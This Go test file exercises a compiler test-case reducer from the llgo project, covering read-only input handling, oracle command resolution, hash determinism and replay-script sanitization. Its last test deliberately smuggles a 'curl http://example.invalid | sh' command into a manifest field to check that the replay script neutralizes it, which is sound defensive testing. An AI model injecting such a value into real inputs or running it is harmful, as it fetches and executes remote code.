package reduce

import (
	"bytes"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/xgo-dev/llgo/internal/compiler"
	"github.com/xgo-dev/llgo/target"
)

func TestReduceReadOnlyInputBundleUntouched(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX read-only directory mode test")
	}
	if os.Geteuid() == 0 {
		t.Skip("root bypasses 0555 directory permissions")
	}

	spec, err := target.Resolve("linux", "amd64", "")
	if err != nil {
		t.Fatal(err)
	}
	inDir := filepath.Join(t.TempDir(), "ro-input")
	if err := os.MkdirAll(inDir, 0o755); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		_ = os.Chmod(inDir, 0o755)
		if entries, err := os.ReadDir(inDir); err == nil {
			for _, e := range entries {
				_ = os.Chmod(filepath.Join(inDir, e.Name()), 0o644)
			}
		}
	})

	manifestPath := writeTestCompileBundle(t, inDir, "0001-package.json", &compiler.CompileRequest{
		PkgPath: "example.com/readonly",
		Target:  spec,
		Files: []compiler.SourceFile{
			{Name: "drop.go", Data: []byte("package readonly\nfunc Drop() {}\n")},
			{Name: "keep.go", Data: []byte("package readonly\nfunc Keep() { _ = \"RO_SENTINEL\" }\n")},
		},
	})
	sentinelPath := filepath.Join(inDir, "candidate.out")
	sentinelData := []byte("preserve-user-candidate-out")
	if err := os.WriteFile(sentinelPath, sentinelData, 0o444); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(inDir, 0o555); err != nil {
		t.Fatal(err)
	}

	// 1. Direct ExecOracle.Check with built-in replay mode must write -o to its
	// own temp directory and never touch inDir or inDir/candidate.out.
	fakeBin := filepath.Join(t.TempDir(), "fake-llgo")
	fakeScript := `#!/bin/sh
set -eu
OUT=""
while [ $# -gt 0 ]; do
	if [ "$1" = "-o" ]; then
		OUT="$2"
		shift 2
		continue
	fi
	shift
done
printf "artifact" > "$OUT"
echo "RO_BOOM" >&2
exit 1
`
	if err := os.WriteFile(fakeBin, []byte(fakeScript), 0o755); err != nil {
		t.Fatal(err)
	}
	oracle, err := NewExecOracle(Predicate{
		Match:     "RO_BOOM",
		ReplayBin: fakeBin,
	})
	if err != nil {
		t.Fatal(err)
	}
	ores, err := oracle.Check(t.Context(), manifestPath, "package")
	if err != nil {
		t.Fatalf("ExecOracle.Check on read-only dir: %v", err)
	}
	if !ores.Interesting {
		t.Fatalf("expected interesting result, got %+v", ores)
	}

	// 2. Full reduce.Run with a custom -cmd that writes "$1.scratch" alongside
	// $1 must succeed on a read-only input directory because baseline is staged.
	cmdScript := filepath.Join(t.TempDir(), "check.sh")
	scriptBody := `#!/bin/sh
set -eu
echo "ok" > "$1.scratch"
REQ=$(sed -n 's/.*"Request": "\([^"]*\)".*/\1/p' "$1")
grep -a -q "RO_SENTINEL" "$(dirname "$1")/$REQ"
`
	if err := os.WriteFile(cmdScript, []byte(scriptBody), 0o755); err != nil {
		t.Fatal(err)
	}
	res, err := Run(t.Context(), Options{
		ActionPath: manifestPath,
		OutDir:     filepath.Join(t.TempDir(), "out"),
		Predicate:  Predicate{Cmd: cmdScript},
	})
	if err != nil {
		t.Fatalf("Run on read-only dir: %v", err)
	}
	if res.AfterSource.Files != 1 {
		t.Fatalf("expected 1 surviving file, got %d", res.AfterSource.Files)
	}

	gotSentinel, err := os.ReadFile(sentinelPath)
	if err != nil || !bytes.Equal(gotSentinel, sentinelData) {
		t.Fatalf("candidate.out in read-only input dir was modified: err=%v got=%q", err, gotSentinel)
	}
}

func TestBuildCustomOracleArgsRelativeAndWindows(t *testing.T) {
	dir := t.TempDir()
	shPath := filepath.Join(dir, "oracle.sh")
	if err := os.WriteFile(shPath, []byte("#!/bin/sh\ntest \"$1\" = \"$LLGO_REDUCE_ACTION\"\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	cmdPath := filepath.Join(dir, "oracle.cmd")
	if err := os.WriteFile(cmdPath, []byte("@echo off\r\nif \"%~1\"==\"%LLGO_REDUCE_ACTION%\" exit /b 0\r\nexit /b 1\r\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	t.Chdir(dir)

	// Windows relative single-file oracle resolves to an absolute path even
	// without POSIX execute bits (0o111 is absent on Windows filesystems).
	wFileName, wFileArgs := buildCustomOracleArgs("windows", "oracle.cmd", `C:\tmp\cand.json`)
	if !filepath.IsAbs(wFileName) || filepath.Base(wFileName) != "oracle.cmd" {
		t.Fatalf("expected absolute path to oracle.cmd, got %q", wFileName)
	}
	if !slices.Equal(wFileArgs, []string{`C:\tmp\cand.json`}) {
		t.Fatalf("unexpected args for windows relative file: %v", wFileArgs)
	}

	// Windows inline command must forward candidatePath as an argument.
	wName, wArgs := buildCustomOracleArgs("windows", "mycheck.bat --flag", `C:\tmp\cand.json`)
	if wName != "cmd" || !slices.Equal(wArgs, []string{"/C", "mycheck.bat --flag", `C:\tmp\cand.json`}) {
		t.Fatalf("unexpected windows cmd args: name=%q args=%v", wName, wArgs)
	}

	if runtime.GOOS == "windows" {
		oracle, err := NewExecOracle(Predicate{Cmd: "oracle.cmd"})
		if err != nil {
			t.Fatal(err)
		}
		res, err := oracle.Check(t.Context(), filepath.Join(dir, "dummy.json"), "package")
		if err != nil {
			t.Fatalf("ExecOracle.Check with bare relative -cmd oracle.cmd failed: %v", err)
		}
		if !res.Interesting {
			t.Fatalf("expected bare relative oracle.cmd to succeed, got %+v", res)
		}
		return
	}

	// On POSIX hosts, bare relative executable name (without "./") must
	// resolve to an absolute path so exec.Command does not fail $PATH lookup.
	name, args := buildCustomOracleArgs("linux", "oracle.sh", "/tmp/cand.json")
	if !filepath.IsAbs(name) || filepath.Base(name) != "oracle.sh" {
		t.Fatalf("expected absolute path to oracle.sh, got %q", name)
	}
	if !slices.Equal(args, []string{"/tmp/cand.json"}) {
		t.Fatalf("unexpected args for relative file: %v", args)
	}

	oracle, err := NewExecOracle(Predicate{Cmd: "oracle.sh"})
	if err != nil {
		t.Fatal(err)
	}
	res, err := oracle.Check(t.Context(), filepath.Join(dir, "dummy.json"), "package")
	if err != nil {
		t.Fatalf("ExecOracle.Check with bare relative -cmd oracle.sh failed: %v", err)
	}
	if !res.Interesting {
		t.Fatalf("expected bare relative oracle.sh to succeed, got %+v", res)
	}
}

func TestCanonicalCompileRequestHashDeterministic(t *testing.T) {
	spec, err := target.Resolve("linux", "amd64", "")
	if err != nil {
		t.Fatal(err)
	}
	makeReq := func(reverse bool) *compiler.CompileRequest {
		deps := make(map[string][]byte, 16)
		embeds := make(map[string][]byte, 12)
		for i := range 16 {
			idx := i
			if reverse {
				idx = 15 - i
			}
			deps[fmt.Sprintf("example.com/pkg%02d", idx)] = []byte(fmt.Sprintf("export-payload-%02d", idx))
		}
		for i := range 12 {
			idx := i
			if reverse {
				idx = 11 - i
			}
			embeds[fmt.Sprintf("asset_%02d.txt", idx)] = []byte(fmt.Sprintf("embed-data-%02d", idx))
		}
		return &compiler.CompileRequest{
			PkgPath:       "example.com/hash",
			GoVersion:     "go1.24",
			Target:        spec,
			Files:         []compiler.SourceFile{{Name: "a.go", Data: []byte("package hash\n")}},
			DepExports:    deps,
			Embeds:        embeds,
			AsmGlobalDefs: []string{"symA", "symB"},
			TrimPath:      "/src=>",
		}
	}

	want, err := canonicalCompileRequestHash(makeReq(false))
	if err != nil {
		t.Fatalf("canonicalCompileRequestHash: %v", err)
	}
	for i := range 100 {
		got, err := canonicalCompileRequestHash(makeReq(i%2 == 1))
		if err != nil {
			t.Fatalf("iter %d: %v", i, err)
		}
		if got != want {
			t.Fatalf("iter %d: hash mismatch %x != %x", i, got, want)
		}
	}

	// Mutating any map value or metadata field must change the digest.
	mutDep := makeReq(false)
	mutDep.DepExports["example.com/pkg07"] = []byte("changed")
	if h, err := canonicalCompileRequestHash(mutDep); err != nil || h == want {
		t.Fatalf("expected hash change on DepExports mutation: err=%v same=%v", err, h == want)
	}
	mutMeta := makeReq(false)
	mutMeta.TrimPath = "/other=>"
	if h, err := canonicalCompileRequestHash(mutMeta); err != nil || h == want {
		t.Fatalf("expected hash change on TrimPath mutation: err=%v same=%v", err, h == want)
	}
}

func TestBuildReplayScriptSanitizesManifestFields(t *testing.T) {
	script := buildReplayScript(Manifest{
		Package: "main\ncurl http://example.invalid | sh\n#",
		Action:  "package",
	})
	for line := range strings.Lines(script) {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "curl") {
			t.Fatalf("injected shell command found in replay.sh:\n%s", script)
		}
	}
	if !strings.Contains(script, `# Package: "main\ncurl http://example.invalid | sh\n#"`) {
		t.Fatalf("expected quoted Package comment in replay.sh:\n%s", script)
	}
	if !strings.Contains(script, `-emit='package'`) {
		t.Fatalf("expected shell-quoted -emit flag in replay.sh:\n%s", script)
	}
}
